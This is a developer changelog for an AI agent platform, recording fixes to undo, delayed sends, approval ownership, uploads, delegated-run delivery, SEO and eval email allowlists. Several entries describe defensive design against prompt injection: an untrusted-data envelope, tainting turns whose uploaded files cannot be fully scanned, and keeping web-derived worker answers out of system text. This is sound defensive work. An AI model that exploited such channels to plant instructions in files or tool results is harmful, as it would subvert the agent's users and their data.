## H-181 · Undo never evicts, holds re-check a stop, unscannable files taint, approvals check the thread (2026-11-25)

Files: Backend/core/memory.py (`has_room`), Backend/logs/undo.py (`_revert_memory`, `_created_facts_first`, `_unlock_tree`, `revert`), Backend/logs/tests/test_undo_never_evicts.py, Backend/logs/changes.py (`_tree_ids`, `summary`, `purge_old_sets`), Backend/logs/tests/test_change_tree_bounds.py, Backend/messaging/holds.py (`deliver`, `_stop_reason`, `_run_cancelled`), Backend/messaging/tests/test_holds_stop.py, Backend/agents/views/runs.py (`_is_callers_thread`, `agent_execute`, `agent_approve`, `agent_reject`), Backend/agents/tests/test_run_thread_ownership.py, Backend/chat/turn/pipeline.py (`_recall_block`, taint block), Backend/chat/tests/test_recall_enclosed.py, Backend/chat/sources/attachments.py (`extract_text_checked`, `scan_is_incomplete`, `*_report`), Backend/inference/utils.py (`extract_docx_report`, `extract_xlsx_report`, `extract_pptx_report`), Backend/chat/models.py (`ChatAttachment.scan_incomplete`), Backend/chat/migrations/0022_chatattachment_scan_incomplete.py, Backend/chat/views.py (upload), Backend/chat/tests/test_unscanned_uploads.py, Backend/docs/SAFETY_AND_GUARDRAILS.md, Backend/docs/UNDO_PLAN.md

A review of the undo, send-window, approval and upload paths found seven things. Each is fixed with a test.

**Undo never makes room by evicting.** Putting back a fact the run removed called `remember()`, which deletes the least recently touched fact in a full category. The undo could delete a fact the run never touched. It now skips with "Skipped: the memory category is full" (`core/memory.py::has_room`; a repeat is a touch and always allowed). A run's own stored facts are forgotten before the facts it pushed out come back, so the room is there for them (`_created_facts_first`). Without that ordering the existing "a pushed-out fact comes back on undo" case would now skip.

**Liveness is read under the lock.** `revert` checked for a live run before `_lock_tree` and nothing after it. A run that started in between could be written under while its files were put back. The check now runs again once the lock is held; a live tree gives the lock back (`_unlock_tree`) and refuses with 409.

**The worker walk is one user's and capped.** `changes._tree_ids` followed child sets whatever their owner and without a limit, so a summary or the retention sweep could read or delete another account's sets. It now filters by user and stops at `CHANGE_LIST_LIMIT` (500). A capped walk makes `summary()` report `incomplete`, and the purge skips a partial tree rather than deleting part of it.

**A held send re-checks before it goes out.** A hold queued while the person was watching was sent whatever happened in its 20 seconds. At delivery it is now cancelled, with the reason in `error`, if the account is paused (`UserProfile.paused_until`), if the agent run that queued it was `cancelled`, or if the chat turn was `stopped` and is still in the run registry. A run or turn that ended normally is not a reason: a hold outlives most turns. The check and the cancel are one conditional update, as every other change of state in this module.

**Unscannable raw files taint the turn.** The model reads a raw PDF or office file whole, but the scan read the text the reader produced, and that could be cut or missing. `ChatAttachment.scan_incomplete` is set at upload when the reader stopped (a PDF past 100 pages, a workbook past its row cap, a deck or Word file it could not open), when the stored text hit `DOCUMENT_EXTRACT_CAP`, or when a document with bytes gave no text (a scanned PDF). The pipeline starts such a turn tainted as `upload`, in every mode. Only raw sends count: a file sent as described text is scanned in full already. Images are never marked, because they have no text to scan. The readers see more: a deck's table cells, group shapes and speaker notes, and a Word file's headers, footers, footnotes and endnotes. The chat reader now delegates to `inference.utils`, which already read tables and notes.

**Approve, reject and resume check the thread.** The thread id comes from the body and a checkpoint is keyed by it alone, so a signed-in user could act on another account's paused run under an agent of their own. A thread that is not the caller's `ExecutionLog` under that agent now gets the same 404 as an unknown id, before anything is recorded or started. Reject is covered too, though the request named approve and resume: it had the same hole.

**Recalled earlier turns are enclosed.** `_recall_block` put earlier snippets into the prompt bare. They now sit inside the turn's `untrusted_data` envelope, under the turn's own tag, and the trusted header stays outside it.

Not changed, by design: the `eval` caller's handling of holds, and the orchestrator's send window. Both are the user's call.

Tests: `logs/tests/test_undo_never_evicts.py`, `logs/tests/test_change_tree_bounds.py`, `messaging/tests/test_holds_stop.py`, `agents/tests/test_run_thread_ownership.py`, `chat/tests/test_recall_enclosed.py`, `chat/tests/test_unscanned_uploads.py`.

## H-183 · HSTS, a strict checkpoint loader, and files that hold the key (2026-11-26)

Files: `Caddyfile`, `~/edge/Caddyfile` (VM), `chat/turn/checkpoints.py`, `chat/tests/test_checkpoint_types.py`, `chat/tools/apicaller.py`, `chat/tests/test_call_api_guards.py`

Three small gaps from the 2026-11-26 deploy review.

**HSTS** is set at the proxy that terminates TLS, the shared `edge-caddy`, the same way its ERP site already did: `max-age=31536000`, no `includeSubDomains` (other subdomains of `kaushaljain.com` belong to other projects) and no `preload` (hard to undo). Not in nginx: its headers are per `location`, so it would have to be repeated in each one.

**Checkpoint types.** LangGraph's loader rebuilds whatever class a checkpoint names and, by default, warns and allows unknown ones; a future version will block them. Every saver now gets `JsonPlusSerializer(allowed_msgpack_modules=checkpoint_types())`, which turns strict mode on today: LangGraph's own safe types plus ours. Strict cuts both ways: a class left off the list comes back as raw data, which would break code expecting the object. So a listener logs every refusal at ERROR, and a test runs two real chat turns on one thread and fails on any refused or unregistered class. Production logs showed exactly one, `llm.usage.TokenUsage`.

**Binary `call_api` responses** are refused, not redacted, when their bytes hold the credential (UTF-8 or UTF-16): replacing bytes inside a PDF or zip corrupts it. Compressed content is not unpacked, so a key inside a deflated stream is not seen; that is the stated limit.

## H-184 · One header row: hub tabs in the page header, Activity in tabs (2026-11-26)

Files: `better-n8n-frontend/src/components/layout/PageHeader.tsx`, `better-n8n-frontend/src/components/layout/HubTabs.tsx`, `better-n8n-frontend/src/components/layout/hubHeader.tsx`, `better-n8n-frontend/src/lib/hubHeader.ts`, `better-n8n-frontend/src/components/layout/PageTabs.tsx`, `better-n8n-frontend/src/lib/activityTabs.ts`, `better-n8n-frontend/src/pages/Runs.tsx`, `better-n8n-frontend/src/lib/commandMenu.ts`, `better-n8n-frontend/playwright.config.ts`, `better-n8n-frontend/tests/e2e/mobile-layout.spec.ts`, `better-n8n-frontend/tests/e2e/page-gutter.spec.ts`

Hub pages stacked two bars: the hub's tab strip, then the page's title row. Now a page with a `PageHeader` draws the hub tabs in the title's place, and the title stays for screen readers; the standalone strip remains for hub pages with no header (Files, Studio) and hides while a header has claimed the tabs. The claim is a counter set in a layout effect, so the strip never flashes above a merged header. The header no longer draws its subtitle (the prop is still accepted). Activity, which was one long scroll of seven sections, is four tabs (Now, Planned, History, Files) kept in `?tab=`; an unknown value lands on Now, only the open tab's sections mount, and an empty Now says so and points at the other two. Ctrl+K now leaves a press an editor already handled (`defaultPrevented`), because CodeMirror binds Control+K on a Mac.

Found by the phone specs before merging: the hidden title, as a direct child of the row, sat under the floating hamburger; tabs with short labels ("Now", "Evals") were 26px wide, so tabs now have `min-w-11`; the empty state's inline links were 20px tall. The mobile spec's overlap check now cuts each box by clipping ancestors, because a hub tab scrolled out of its strip kept a box under the hamburger while showing nothing. Trade-off kept: on a phone, a hub whose page has a wide action button can scroll its first tab out of view; the strip scrolls sideways to it.

The E2E harness sent the rate-lane header on every browser request (`extraHTTPHeaders`), which made every cross-origin API call (and Google Fonts) fail CORS preflight, so most signed-in specs ended on /login. It now rides only on the Node-side sign-ups.

## H-185 · A delegated run's result always reaches the conversation (2026-11-27)

Files: Backend/chat/tools/agents.py, Backend/chat/tools/tasks.py, Backend/agents/agent/tasks.py, Backend/agents/agent/runtime.py, Backend/chat/turn/history.py, Backend/chat/turn/todos.py, Backend/chat/turn/pipeline.py, Backend/chat/turn/runs.py, Backend/chat/views.py, Backend/chat/urls.py, Backend/chat/serializers.py, Backend/logs/models.py, Backend/logs/activity.py, Backend/logs/activity_urls.py, Backend/notifications/utils.py, Backend/workflow_backend/thresholds.py, Backend/agents/migrations/0029_raise_default_run_seconds.py, Backend/logs/migrations/0028_executionlog_chat_session.py, Backend/chat/tests/test_delegated_results.py, better-n8n-frontend/src/components/plan/PlanView.tsx, better-n8n-frontend/src/components/plan/PlanDock.tsx, better-n8n-frontend/src/lib/planView.ts, better-n8n-frontend/src/lib/chatEvents.ts, better-n8n-frontend/src/features/chat/components/StandaloneChat.tsx, better-n8n-frontend/src/features/chat/components/ThisChatMenu.tsx, better-n8n-frontend/src/hooks/useHITLReminders.ts, better-n8n-frontend/src/components/activity/RecentList.tsx, better-n8n-frontend/src/pages/Runs.tsx, better-n8n-frontend/src/types/agentConfig.ts, mobile-native/src/features/builder/config.ts

The incident (prod, 2026-11-27): chat started a Research Analyst run for chilli prices. `run_agent` waited 60 s and handed back an execution id. `get_agent_run` did not wait at all, so the model called it eleven times in two minutes (660k tokens), wrote "still compiling the CSV, no output yet", and ended the turn six seconds before the run finished with a full, sourced table. Nothing brought the answer back: it sat in /runs, the plan dock pulsed "doing" for ever, and the next turns told the user the earlier data "could not be verified". Nothing failed; the result was simply dropped.

What changed:

- **Waits are long and real.** `run_agent`, `answer_subagent` and now `get_agent_run` wait 300 s by default, 900 s at most (`AGENT_RUN_DEFAULT_WAIT` / `AGENT_RUN_MAX_WAIT`). A message from the person ends the wait early (steer or notice), so a long wait never holds them up.
- **A run that outlives the wait is adopted** (`chat/tools/tasks.py::adopt_run`) into the lead's task records with `kind='agent_run'`, so the machinery `start_tasks` already had applies: `await_reports` holds the answer open, `take_reports` tells the lead at its next step. The report line **points at** the answer (`get_agent_run`) and never inlines it: reports reach the model as system text, outside the untrusted envelope, and a worker's answer is built from web pages.
- **Late delivery.** If no lead turn is running when the run ends (Stop, time limit, await rounds spent), `post_run_result` writes the result into the chat as an assistant message carrying `metadata.delegated_run`, and sends an `agent_update` notification whose socket frame names the session, so an open chat reloads. History replays that message as a one-line pointer (`history._delegated_run_pointer`), for the same envelope reason. `mark_heard` stops a result the lead already read from being reported or posted again.
- **Transcripts survive failure.** `run_transcript` reads `AgentTurn`/`AgentStep` (thoughts, replies, calls, newest kept within 12k chars). A failed, timed-out or stopped run returns it automatically; `include_transcript` returns it for any run.
- **Plans settle.** An ended turn leaves no step `doing` (`todos.settle`: blocked, "Not finished when the reply ended.", old note kept after). A stopped turn now keeps its streamed plan (`runs.last_plan`), so the dock does not fall back to an older reply's live-looking plan. The dock settles old rows client-side too (`settleHistory`). A person can tick a step done or reopen it (`POST .../messages/{mid}/plan/`, a revision marked `by: user`; 409 while the chat is running).
- **Spend per conversation.** `ExecutionLog.chat_session` (nullable, SET_NULL) records the chat a run worked for, resolved at open time from the starter's session key; a worker started by an agent that chat started follows the thread back (`runtime._conversation_of`). The session detail returns `agent_spend` {cost_usd, runs}, shown under "Cost so far".
- **Activity shows what finished** in the last 24 h (`GET /api/activity/recent/`): runs, delegated ones included, and each chat's latest reply.
- **Default run time 15 → 60 min** (`DEFAULT_RUN_SECONDS`, twinned in both builders). Migration `orchestrator.0029` moves agents saved at exactly 900 s, which is what the builders wrote for anyone who never touched it; any other value was a person's choice and stays.

Known limits: adoption and late delivery are in-process (like the task registry and `ChatRun`); a restart loses the follower, and the orphan sweep then fails the run without telling the chat. Code-task (`start_tasks`) results are still not posted into the chat when the lead's turn has ended.

## H-186 · Skills: their own builder section, own skills only (2026-11-27)

Files: Backend/skills/serializers.py, Backend/skills/tests/test_used_by.py, better-n8n-frontend/src/pages/AgentBuilder.tsx, better-n8n-frontend/src/lib/agentAdvanced.ts, better-n8n-frontend/src/api/skills.ts, mobile-native/src/features/builder/screens/Access.tsx, mobile-native/src/features/skills/types.ts

The builder opens on Essentials, which had no Skills control; the picker lived under All settings, Tools, "Context it is given". People reasonably concluded agents could not be given skills. Skills is now its own section in both views (one block drawn twice, like the other shared blocks), and `skills` is an Essentials field so the "N other settings are changed" count does not treat it as hidden. Any number can be attached, as before: every attached skill goes into the system prompt in full on every run (`agents/agent/runtime.py`).

The picker also listed public skills other people shared, but `AgentSerializer.validate_skills` and the runtime accept only the owner's ids, so picking one failed the save with "No such skill". The list now carries `is_mine` and both pickers offer only those, pointing at Fork for a public one. We chose fork-first over letting agents read shared rows live: a live row's owner could edit or unshare it and silently change, or empty, what someone else's scheduled agent is told.

## H-187 · Session records are never deleted; late results for coding tasks; failures tell someone (2026-11-27)

Files: Backend/chat/models.py, Backend/chat/views.py, Backend/chat/turn/pipeline.py, Backend/chat/turn/runs.py, Backend/chat/turn/todos.py, Backend/chat/tools/tasks.py, Backend/agents/agent/runtime.py, Backend/agents/recovery.py, Backend/chat/tests/test_delegated_results.py, better-n8n-frontend/src/api/chat.ts, better-n8n-frontend/src/features/chat/lib/records.ts, better-n8n-frontend/src/features/chat/components/StandaloneChat.tsx, better-n8n-frontend/src/features/chat/components/ChatMessageItem.tsx

Follow-up to H-185, closing the gaps it listed.

- **Session records.** `ChatMessage.RECORD_KEY` (`metadata.record`) marks what happened to a turn or to work it started: a reply that failed, a reply that was stopped, an agent result posted after its turn. Records are the conversation's log, so nothing deletes them: a rewind (retry, edit, take back) removes the other messages in its range and leaves records where they were (`delete_message` answers 200 with `kept`), deleting one alone is 409, and the client keeps them on screen through a rewind (`features/chat/lib/records.ts::keepRecords`) and does not offer Delete on them. Before this, a retry erased the record of the failure and any agent result that had landed after it.
- **A failed turn is kept.** The stream view catches both a `TurnError` and an unexpected exception after the question was saved (`runs.turn_user_message_id`), and writes a record with what had streamed, the plan settled with "The reply failed before this finished.", and the error in words (`persist_interrupted_answer(..., failure=)`). The error frame carries it as `ai_response`, so it appears at once; it used to live only in a toast and was gone on reload. A turn refused before the question was saved (preflight, the sanitizer) still saves nothing.
- **Coding tasks deliver late too.** A `start_tasks` worker that ends after the lead's turn is posted into the chat through the same `_deliver_late` path as an adopted `run_agent` run. `post_run_result` is idempotent per execution id, so two posters cannot double it.
- **Failures nobody watches notify the owner.** A top-level run with caller `trigger` or `mission` that ends `failed` or `timeout` sends a `workflow_failed` notification linking to the run (`runtime.tell_owner_run_failed`, from `_close_log`); the type existed with no sender. A run the orphan sweep fails after a restart is reported the same way, and if a chat started it the chat gets the record (`recovery._tell_someone`), since the in-process follower died with the process.

Left: the non-streaming `POST .../message/` route does not record a failed turn (no run registry there; the web and mobile apps use the stream).

## H-188 · Decks stop looking alike; template briefs and skills rewritten (2026-11-27)

Files: Backend/office/themes.py, Backend/office/deck.py, Backend/chat/tools/office.py, Backend/chat/tests/test_office.py, better-n8n-frontend/src/components/files/OfficePreview.tsx, better-n8n-frontend/src/components/apps/OfficeEditors.tsx, better-n8n-frontend/src/lib/officeSpec.ts, Backend/agents/gallery/, Backend/agents/playbooks/code/, Backend/skills/catalogue.py, Backend/skills/management/commands/seed_skills.py, Backend/skills/tests/test_catalogue.py

**Why every deck looked the same.** H-050 put all visual decisions in code on purpose (the model picks a layout and a theme, `deck.py` draws), which is right for consistency, but three things made it uniform rather than consistent: only three themes existed, two of them white with a blue or purple accent in Calibri/Arial; the `render_deck` schema advertised "clean (default)", so models almost always omitted the theme; and the tool and the Slides brief said little about storyline or layout choice, so models wrote label titles over bullet slide after bullet slide. Same geometry + same theme + same layout = the same deck.

**What changed.** Six themes were added (`executive`, `midnight`, `warm`, `forest`, `mono`, `vivid`) that differ in typography (Georgia, Segoe UI, Trebuchet MS, Arial Black, all fonts PowerPoint ships) as well as colour; every accent clears 4.5:1 against its background except the pre-existing `clean` and `dark` (4.4 and 3.6 on-accent, both used only at large sizes). `THEME_GUIDE` says when each fits and is written into the schema, so the model chooses by audience instead of taking the default; a test fails if a theme has no line. The tool description now teaches the deck method: pick a theme, storyline first, takeaway titles, vary layouts (never more than two bullet slides in a row), four one-line bullets at most. Layout geometry is unchanged, so every deck still reads as one product. The preview receives the theme's fonts (`heading_font`, `body_font`; absent on older decks, which fall back to a sans stack) and the editor's theme list is a pinned twin of `THEME_NAMES` (tested).

**Template briefs.** All 48 gallery briefs were rewritten to one structure: role, DONE MEANS, METHOD, QUALITY BAR, OUTPUT, BOUNDARIES, with the domain's standard practice written in (pyramid principle for decks, Conventional Commits for the integrator, Keep a Changelog, structured interviews and bias-free screening for hiring, AR aging buckets, SCR/BLUF for reports). Tool names are unchanged. Config: `effort: high` on the reasoning-heavy roles (reviewer, architect, debugger, coding lead, deep research, super agent), temperatures tuned (resume screener 0.1 for consistent scoring; ad copy 0.8, content writer and designer 0.7, slides 0.4 for variety), and Extractor gained the `scrape` grant its brief always relied on. The changelog writer's brief no longer says it reads git: it holds no `shell` grant, and adding one would make the support pack fail to install without a workspace. Installed agents are copies, so existing agents keep their old briefs until reinstalled or edited.

**Playbooks.** `python-testing` and `ts-react` described this repository (`from chat.models import`, `better-n8n-frontend/`), but they are attached to coding agents working in the user's own repositories. They now tell the agent to discover and follow the repo's own conventions.

**Skills.** The seed catalogue moved to `skills/catalogue.py`, was rewritten to the same structure, and grew from 14 to 24 (REST API design, unit test design, data visualisation, process automation, incident postmortem, cold outreach, presentation storytelling, financial statement analysis, business writing, PRD). Titles are identities for `seed_skills` (matched on user + title), so the original 14 keep theirs and update in place for anyone who re-runs the command.

## H-189 · SEO and indexing (2026-11-27)

Files: `better-n8n-frontend/index.html`, `better-n8n-frontend/public/robots.txt`, `public/sitemap.xml`, `public/site.webmanifest`, `public/favicon.ico`, `public/og-image.png`, `better-n8n-frontend/nginx.conf`, `better-n8n-frontend/src/lib/seo.ts`, `src/hooks/useDocumentHead.ts`, `src/App.tsx`, `src/pages/PublicAgent.tsx`, `src/pages/PublishedPageView.tsx`, `src/lib/__tests__/nginxRoutes.test.ts`, `src/lib/__tests__/seo.test.ts`, `Backend/core/http/preview.py`, `Backend/agents/views/seo.py`, `Backend/agents/views/gallery.py`, `Backend/inference/page_views.py`, `Backend/workflow_backend/urls.py`, `Backend/workflow_backend/settings/base.py`

**Soft 404s.** Every unknown path used to return `index.html` with status 200, so a crawler found an endless set of "pages" that all had the same empty title, and its crawl budget went to them. Now a path that is neither a file nor a known route gets a real 404 whose body is still the app shell, so the app's own not-found page renders. The list of known routes lives in two places: the `<Route>` lines in `App.tsx` and the SPA `location ~` regexes in `nginx.conf`. `src/lib/__tests__/nginxRoutes.test.ts` reads both as text and fails when a route has no nginx entry, so a new page cannot become a soft 404 without anyone noticing.

**What is indexable.** The landing page, `/privacy`, `/terms`, and the public shared pages `/a/` and `/p/` are indexable. Sign-in pages and the signed-in app get `X-Robots-Tag: noindex` and are deliberately *not* disallowed in `robots.txt`: a disallowed URL is never fetched, so its `noindex` is never read and the bare URL can still be listed. `robots.txt` disallows only `/api/`, `/admin/`, `/ws/` and `/media/`, with two longer `Allow` rules for `/api/orchestrator/public/agents/` and `/api/inference/public/pages/`. Googlebot renders `/a/` and `/p/` with JavaScript and its fetches obey `robots.txt`, so blocking those two routes would index the shared pages empty. A new public page that reads another `/api/` route needs its own `Allow` line.

**Preview bots get server HTML; Googlebot does not.** Link-preview bots (Slack, Facebook, X, WhatsApp, Discord and so on) do not run JavaScript, so a shared `/a/` or `/p/` link would unfurl as the empty shell. nginx sends only those user agents to `/api/seo/a/<slug>/` or `/api/seo/p/<slug>/`, which return a small HTML document with the real name, description and Open Graph and Twitter tags. Googlebot renders JavaScript and must see the real page, so it is not on the list: giving it a different document would be cloaking. The preview uses the same visibility rule as the public JSON routes (`gallery.public_shared_agent`, `inference/page_views.py::_public_page`), and every refusal is the same 404 body, so the preview cannot be used to find private slugs.

**Head per route.** The SPA writes the title, description, canonical link, Open Graph URL and the robots meta on each navigation (`hooks/useDocumentHead.ts`, table in `lib/seo.ts`). It sets the title only when the pathname changes, so the chat's progress marker is not overwritten on every render. A page that learns its own name after loading (a shared agent, a published page) calls `setDocumentHead`, and the override is tied to its path so it cannot leak to another page.

**nginx gotchas that cost time.** `add_header` inside a location drops every header set at server level, so each location that serves `index.html` repeats the full set. Without `always`, nginx sends no `add_header` on a 404, and the fallback 404 would lose its no-cache header; every header in the SEO locations therefore has `always`. `error_page 404 /index.html` is set only in `location /`, so the API and asset 404s stay as they were.

## H-190 · Public landing page; the guest chat moves to /chat (2026-11-27)

Files: better-n8n-frontend/src/features/landing/ (content.ts, LandingPage.tsx, index.ts, __tests__/landingFaqJsonLd.test.ts), better-n8n-frontend/src/App.tsx, better-n8n-frontend/src/lib/seo.ts, better-n8n-frontend/src/lib/__tests__/seo.test.ts, better-n8n-frontend/src/lib/navigation.ts, better-n8n-frontend/src/lib/__tests__/navTarget.test.ts, better-n8n-frontend/src/components/layout/Sidebar.tsx, better-n8n-frontend/src/components/layout/MobileBottomNav.tsx, better-n8n-frontend/src/pages/NotFound.tsx, better-n8n-frontend/nginx.conf, better-n8n-frontend/index.html, better-n8n-frontend/tests/e2e/landing.spec.ts, better-n8n-frontend/BEGINNER_GUIDE.md, better-n8n-frontend/FRONTEND_STRUCTURE.md, FEATURE_MAP.md

**Why `/` is the landing page.** A visitor who opens the site, or a search engine that crawls it, got the guest chat at `/`: a bare assistant with no context, which answers no question a stranger arrives with and gives a crawler nothing to index. `/` now renders a public page that says what AIAAS is, shows one chat turn that delegates, and links to the guest chat and sign-up. The page is a direct import, not a lazy one, because it is the entry page and must paint without a second fetch. It makes no API call. While the session is still loading it renders the page rather than the loader, so a crawler and a first paint both get content; only a session that resolves as signed-in is sent on to `/ai-chat`.

**Why the guest chat moved to `/chat`.** Its screens (the guest banner, the chat, the "Log in" toasts) are an app surface, and the same `/` could not be both the marketing page and the chat. The guest chat's shell is unchanged; a signed-in user at `/chat` goes to `/ai-chat`. Everything that meant the guest chat now means `/chat`: the sidebar's New chat and Ask, the phone bar's New, and "Go to chat" on the 404 page. The sidebar logo still goes to `/`, which for a guest is now the landing page. The Ask item was already `guestOk`, yet for a guest it linked to `/ai-chat`, a protected route, so a guest was bounced to the login screen. `navTarget` sends a guest's Ask to `/chat` and leaves every other item alone.

**Why `/chat` is noindex.** It is an app surface, not a page to rank. Search should find the landing page at `/`, and a bare chat is the wrong thing to show a stranger from a search result. It is in `seo.ts`'s table as noindex and in nginx's noindex group, not the indexable one. robots.txt does not disallow it, so a crawler can read the `X-Robots-Tag` header (H-189). The sitemap keeps `/`, `/privacy` and `/terms` and does not list `/chat`.

**Why the FAQ data is shared with the JSON-LD and tested.** Google asks that FAQPage structured data match the text the page shows, and two hand-kept copies drift. `content.ts` holds the questions and answers as plain data; the page renders them; `index.html` carries the same strings as FAQPage JSON-LD. `__tests__/landingFaqJsonLd.test.ts` reads `index.html` as text, parses its JSON-LD and fails unless the FAQPage's questions and answers equal `content.ts` in order. The same test checks that the static block inside `#root`, which crawlers that do not run JavaScript read, carries the hero title, the sub-line and each feature's title and sentence. The static block is kept visible, as H-189 left it: React replaces `#root` on mount, so people on a working browser never see it.

**Copy is limited to what the app does.** Each claim comes from FEATURE_MAP, README, CONNECTOR_CATALOGUE (Notion and the Google connectors are live), Terms and Privacy, and "early access" is the Terms' own word. The mobile app is described as being built and not yet released, which MOBILE_APP_PLAN says. Template names and one-line descriptions are copied from `Backend/agents/gallery/` as they stand on this date; they are not generated from it, so an edit there needs the same edit in `content.ts`.

**Judgement calls.** The page's links are styled as buttons, not `Button`, because `Button` renders a `<button>` and these navigate; they use `Button`'s heights, radius and weight. Padding is 16 px on phones written as `px-[16px]`, because the app's root font size is 14 px and Tailwind's `px-4` would be 14 px. The mock chat is `aria-hidden` and pure markup, with no screenshot. nginx's comment now says robots.txt does not disallow the sign-in and app pages; the earlier comment said they were listed there, which H-189 had already removed.

## H-191 · Artifact tools state capabilities, not taste; decks take any colours and fonts (2026-11-27)

Files: Backend/office/themes.py, Backend/office/deck.py, Backend/chat/tools/office.py, Backend/chat/tools/charts.py, Backend/chat/commands/library.py, Backend/inference/office_edit.py, Backend/agents/gallery/office.py, Backend/agents/gallery/data.py, Backend/agents/gallery/research.py, Backend/agents/gallery/standalone.py, Backend/chat/tests/test_office.py, Backend/inference/tests/test_office_edit.py, better-n8n-frontend/src/lib/officeSpec.ts

H-188 fixed same-looking decks by telling the model how to build one: a "when to use it" line per theme, a storyline, takeaway titles, at most two bullet slides in a row, at most 4 bullets. The user's rule (2026-11-27): a tool tells the model what the artifact *can* be, never what it *should* be; taste imposed in the tool or the agent hampers creativity and steerability. So:

- **Tool descriptions say what the tool does.** `render_deck`, `render_chart`, `render_workbook`, `render_document`, `render_pdf` and `render_diagram` lost their style rules ("pick the chart from the data's job", "a sentence, not a label", "do not fall back on clean", "keep calculations live"...). Limits stay, because a limit is a fact about the tool. `THEME_GUIDE` is gone; `themes.describe()` states each theme's values (background, text, accent, fonts, title slide). No description names a default, and `render_deck` requires `theme`, so the model always chooses one. `DEFAULT_THEME` is now only a fallback for specs saved without a theme (imports, old files).
- **Decks are steerable past the presets.** `render_deck` takes `style`: any of the theme's colours (hex), `heading_font`, `body_font`, `accent_title`, `palette`. Unset tokens come from the named theme. The one derived value is `on_accent` when only `accent` is given (white or near-black by luminance): that is legibility, not taste. The overrides are stored in the preview's `theme.style`, and `office_edit` keeps them when the editor saves with only the theme name. Geometry stays fixed in `deck.py`; that is what stops text running off the slide.
- **Slash commands and briefs.** `/deck`, `/doc`, `/sheet` and `/diagram` no longer add style rules. `/chart` keeps only the two integrity rules: a missing value is never a zero, and computed figures come from code. The Slides brief takes the user's direction and, where there is none, says what it chose. The research, designer and dashboard briefs lost their fixed theme, layout and chart picks.
- **Kept on purpose:** rules about truth (source every figure, never invent data); what a template's deliverable contains (which sheets, which sections), because that is the template's job; and the opt-in "Presentation Storytelling and Slide Design" skill, because a skill is advice the user chooses to attach.

## H-192 · A stop kept on the chat, watched workers hold, every turn exit closes its set, evals send only to an allowlist (2026-12-09)

Files: Backend/messaging/holds.py (`should_hold`, `_stop_reason`, `_chat_stopped_since`), Backend/chat/models.py (`ChatSession.stopped_at`), Backend/chat/migrations/0023_chatsession_stopped_at.py, Backend/chat/views.py (`stop_message_stream`), Backend/agents/grants.py (`is_attended`), Backend/agents/agent/runtime.py (`run_agent`, `_remember_attended`), Backend/chat/turn/agent.py (`TurnContext.attended`, `_tool_context`), Backend/chat/tools/agents.py (`worker_caller`, `delegator_attended`, `invoke_subagent`), Backend/chat/tools/tasks.py (`start_tasks`), Backend/chat/turn/pipeline.py (`run_chat_turn`, `_run_chat_turn`), Backend/core/safety/outbound.py (`disclose`, `recipient_allowed`, `eval_allowlist`, `eval_refusal`), Backend/chat/tools/talk.py (`message_send`), Backend/chat/tools/google/gmail.py (`gmail_send_message`, `_all_recipients`), Backend/workflow_backend/settings/base.py (`EVAL_SEND_ALLOWLIST`), Backend/.env.example, Backend/messaging/tests/test_holds_stop.py, Backend/messaging/tests/test_holds.py, Backend/agents/tests/test_attended_workers.py, Backend/chat/tests/test_change_close.py, Backend/chat/tests/test_eval_sends.py, Backend/docs/SAFETY_AND_GUARDRAILS.md, Backend/docs/UNDO_PLAN.md, Backend/docs/OPEN_WORK.md, Backend/docs/API.md, Backend/messaging/README.md, CLAUDE.md

Four findings from the 2026-11-25 reviews, each fixed with a test.

**A stop is kept on the chat.** `_stop_reason` read the chat stop from the in-process run registry, keyed by session id. The next turn on the same chat replaces that entry, and a restart or the 300 s collection empties it, so a stop pressed while a send was waiting could be lost and the send went out. The stop route now writes `ChatSession.stopped_at` before anything else, and a hold is cancelled when Stop was pressed at or after it was queued, in the chat it came from or in the chat its worker worked for (`ExecutionLog.chat_session`), owner matched. The registry stays as a second look: it also catches a hold whose insert finished on its thread just after the stop. Consequence, accepted as the conservative side: a Stop also cancels a send an *earlier* turn of the same chat queued less than 20 s before.

**A worker of a watched chat holds its sends** (owner decision; UNDO_PLAN §11 Q2). `invoke_subagent` and `start_tasks` start `orchestrator` runs, and `orchestrator` counted as unattended, so a send the person was watching went out at once. "Watched" is now one rule, `agents/grants.py::is_attended(caller, inherited)`: `chat` and `api` yes; `trigger`, `mission`, `eval` never; `orchestrator` exactly when its delegator was. The delegation tools pass it down (`delegator_attended`), `run_agent` stamps it on the log (`input_data['attended']`, as `parent_autonomy` is) so a resume keeps it, and it rides `TurnContext.attended` into the tool context for `should_hold`. Only the send window reads it: the recipient allowlist, the AI disclosure, `allow_unattended` and `publish_page` still treat `orchestrator` as unattended, because there the stricter answer is the safe one. Found on the way and fixed: the `run_agent` tool started its worker as `chat` whatever called it, so a schedule's worker ran as a watched chat run, with no `allow_unattended` check, no recipient allowlist and no disclosure. `worker_caller` now starts an `orchestrator` worker for an unwatched delegator. A schedule that delegates through `run_agent` to an agent without `allow_unattended` is now refused, as one through `invoke_subagent` always was.

**Every exit from a chat turn closes its change set.** The set was closed on the answer, on a stop, and on errors raised inside the graph, but an exception before the graph (a slash command, the seed tool, the injection checks) or after it (pricing, the payer lookup, the message write) left it `open`, so undo read the chat as still running until the idle window. `run_chat_turn` is now a thin wrapper around `_run_chat_turn` that closes the turn's set on any exception once the person's message exists; the two inner close branches went with it. A pause for approval returns, so its set stays open as before. A process that dies mid-turn still leaves the set open; the idle window covers that.

**Evals send only to an allowlist, and always disclose** (the conservative option). An eval outside an eval world reached the real send tools with no hold, no disclosure and no allowlist, so evaluating a mailbox agent emailed real people. `core/safety/outbound.py::eval_refusal` now refuses an eval send unless every recipient (to, cc and bcc for email) is on `EVAL_SEND_ALLOWLIST`, which is empty by default, so by default no eval sends for real. An email reply with no named `to` is refused, since its recipient is unknown until send time. `disclose` adds the AI line to everything an eval sends, even under `OUTBOUND_AI_DISCLOSURE=never`. The allowlist matcher is the one `talk.py` already used, moved to `outbound.recipient_allowed`. Eval worlds are unchanged: their simulators answer before a send tool runs. Not covered: `calendar_create_event` (invites go out at once) and `call_api`, which are not in `SEND_TOOLS`.

Tests: `messaging/tests/test_holds_stop.py::StopIsKeptOnTheChatTests`, `agents/tests/test_attended_workers.py`, `chat/tests/test_change_close.py` (the two `dies` cases), `chat/tests/test_eval_sends.py`.

## H-193 · Scanned PDFs are read from their page pictures; too many images taint (2026-12-09)

